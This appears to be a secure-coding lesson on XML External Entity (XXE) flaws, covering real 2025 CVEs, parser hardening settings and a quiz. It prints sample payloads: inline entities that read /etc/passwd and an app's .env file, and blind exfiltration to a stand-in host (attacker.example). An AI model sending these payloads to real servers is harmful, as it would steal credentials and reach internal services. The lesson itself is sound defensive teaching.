<!--
  Sources:
  https://cwe.mitre.org/data/definitions/611.html
  https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html
  https://nvd.nist.gov/vuln/detail/CVE-2025-58360 (GeoServer WMS GetMap XXE, CISA KEV 2025-12-11)
  https://github.com/advisories/GHSA-fjf5-xgmq-5525 (GeoServer advisory)
  https://nvd.nist.gov/vuln/detail/CVE-2025-2775 (SysAid On-Prem Checkin XXE, CISA KEV 2025-07-22)
  https://thehackernews.com/2025/05/sysaid-patches-4-critical-flaws.html
  https://advisories.gitlab.com/pkg/maven/fr.opensagres.xdocreport/fr.opensagres.xdocreport.document/CVE-2025-65482/ (XDocReport .docx XXE)
  https://pypi.org/project/defusedxml/
  https://gitlab.gnome.org/GNOME/libxml2 include/libxml/parser.h (XML_PARSE_NOENT/DTDLOAD/NONET/NO_XXE docs) and NEWS (2.13: NO_XXE added, HTTP off by default; 2.15: built-in HTTP client removed)
  https://github.com/dotnet/runtime src/libraries/System.Private.Xml/src/System/Xml/Core/XmlReaderSettings.cs (defaults: DtdProcessing.Prohibit, MaxCharactersFromEntities = 1e7)
  https://www.npmjs.com/package/libxmljs2 (README: "NO LONGER MAINTAINED")
-->
# CWE-611
order: 29
name: Improper Restriction of XML External Entity Reference
short: XML External Entities (XXE)
category: Files & Data

## Summary
XML has a feature most developers never use on purpose: a document can carry its own *Document Type Definition* (DTD), and the DTD can declare **entities**, named placeholders that the parser expands. An *external* entity tells the parser to fetch its value from a URI: `<!ENTITY x SYSTEM "file:///etc/passwd">`. If the server's parser honours that declaration, the attacker decides which file or URL the server reads, and the contents end up inside the parsed document. Walk-through: an invoice API accepts XML and echoes back the `<customer>` field in its confirmation. The attacker sends `<!DOCTYPE inv [<!ENTITY x SYSTEM "file:///app/config/.env">]><inv><customer>&x;</customer></inv>`. The parser reads `.env`, substitutes it for `&x;`, and the response helpfully shows "Invoice created for DATABASE_URL=postgres://…". When nothing is echoed back, the attack can still work *blind* if the parser also resolves external parameter entities and the server can reach the attacker: a parameter entity loads an attacker-hosted DTD that glues the file contents into a URL (`http://attacker.example/?d=%file;`), so the server sends the secret out itself. XML also hides in places that don't look like XML: SOAP and SAML, RSS feeds, SVG images, and Office files (`.docx` and `.xlsx` are ZIP archives full of XML).

## Impact
Reading local files (configuration, keys, source code, cloud credentials), **server-side request forgery** through `http://` entities that reach internal services and cloud metadata endpoints, and denial of service: the "billion laughs" document nests entities so ten lines expand to gigabytes (CWE-776). Some stacks escalate further, for example Java's `jar:` or PHP's `expect://` handlers. XXE is old, but it keeps shipping. In 2025 CISA added two XXE bugs to its Known Exploited Vulnerabilities catalog: SysAid On-Prem's unauthenticated *Checkin* endpoint (CVE-2025-2775), where researchers fetched the file holding the administrator password and chained it to remote code execution, and GeoServer's WMS `GetMap` request (CVE-2025-58360), which let unauthenticated attackers read files and make SSRF requests from map servers. The same year XDocReport, a Java library that fills in `.docx` templates, was found parsing uploaded documents with external entities enabled (CVE-2025-65482).

## Prevention
- Disable DTDs entirely when you can (`disallow-doctype-decl` in Java, `DtdProcessing.Prohibit` in .NET). Real-world business XML almost never needs an inline DTD, and with no DTD there are no entities to abuse.
- If DTDs must stay, turn off external entity and external DTD loading, entity expansion, XInclude and network access separately (`XML_PARSE_NO_XXE` in libxml2 2.13+, `XmlResolver = null`, `resolve_entities=False`). Each parser has its own switches; the OWASP XXE Prevention Cheat Sheet lists them per language.
- Prefer hardened wrappers such as Python's `defusedxml`, and know your parser's defaults: they differ between libraries and versions, and between the same library's `DocumentBuilder`, `SAXParser` and `XMLInputFactory`.
- Apply the same settings to every XML path, including SAML, SOAP, SVG uploads, Office files and XSLT, not just the endpoint that obviously accepts XML.
- Where you control the format, use JSON or another format without entity expansion.
- Defence in depth: run the parser with no access to secrets it doesn't need, and block outbound traffic from the server so blind exfiltration and SSRF fail.
- Add a regression test that posts an `<!ENTITY x SYSTEM "file:///etc/hostname">` document and asserts it is rejected or the entity stays unexpanded.

## Quiz
Q: What does `<!ENTITY x SYSTEM "file:///etc/passwd">` followed by `&x;` in the body ask the parser to do?
- [ ] Validate the document against the schema stored at `/etc/passwd`
- [x] Read `/etc/passwd` and insert its contents wherever `&x;` appears
- [ ] Nothing, because entity declarations are comments
> `SYSTEM` entities are fetched from a URI. A parser that resolves them reads the file (or URL) with the server's permissions and places the contents into the document, where the application may echo, store or log them.

Q: The server never shows any parsed values in its response. Is it safe from XXE?
- [ ] Yes, because the attacker can't see what was read
- [x] No: an external DTD with parameter entities can put the file contents into a URL the server requests from the attacker's host (blind, out-of-band XXE)
- [ ] Yes, as long as the response is JSON
> Blind XXE uses the parser itself to exfiltrate: `%file;` holds the secret and another entity requests `http://attacker.example/?d=%file;`. Blocking outbound traffic helps, but the fix is to stop resolving external entities.

Q: Which is the most robust fix for Java's `DocumentBuilderFactory` when the application never needs DTDs?
- [ ] Removing the string `<!ENTITY` from the input before parsing
- [ ] Wrapping the parse in a try/catch
- [x] `setFeature("http://apache.org/xml/features/disallow-doctype-decl", true)`
> Disallowing `DOCTYPE` rejects every document that declares a DTD, so there's no way to declare an entity at all. Input filtering is easily bypassed: the document can be sent as UTF-16, or it can reference an attacker-hosted DTD (`<!DOCTYPE inv SYSTEM "http://attacker.example/x.dtd">`) so the entity declarations never appear in the request.

Q: Your API only accepts JSON. Where could XML still reach an XML parser?
- [ ] Nowhere
- [x] Uploaded `.docx`/`.xlsx` files, SVG images, SAML login responses and any SOAP or RSS integration
- [ ] Only through the `Content-Type: application/xml` header
> Office documents are ZIPs of XML parts, SVG is XML, and SAML assertions are XML. XDocReport's 2025 bug (CVE-2025-65482) was XXE triggered by an uploaded `.docx`.

Q: Why is the "billion laughs" document dangerous even with external entities disabled?
- [ ] It reads files through internal entities
- [x] Nested internal entities (`lol9` → ten `lol8` → …) expand a tiny document into gigabytes of text, exhausting memory and CPU
- [ ] It only affects XML signature validation
> Billion laughs (CWE-776) needs no network or files, just entity expansion. Disabling DTDs stops it; otherwise keep the parser's expansion limits on (for example .NET's `MaxCharactersFromEntities` or libxml2's default limits without `XML_PARSE_HUGE`).
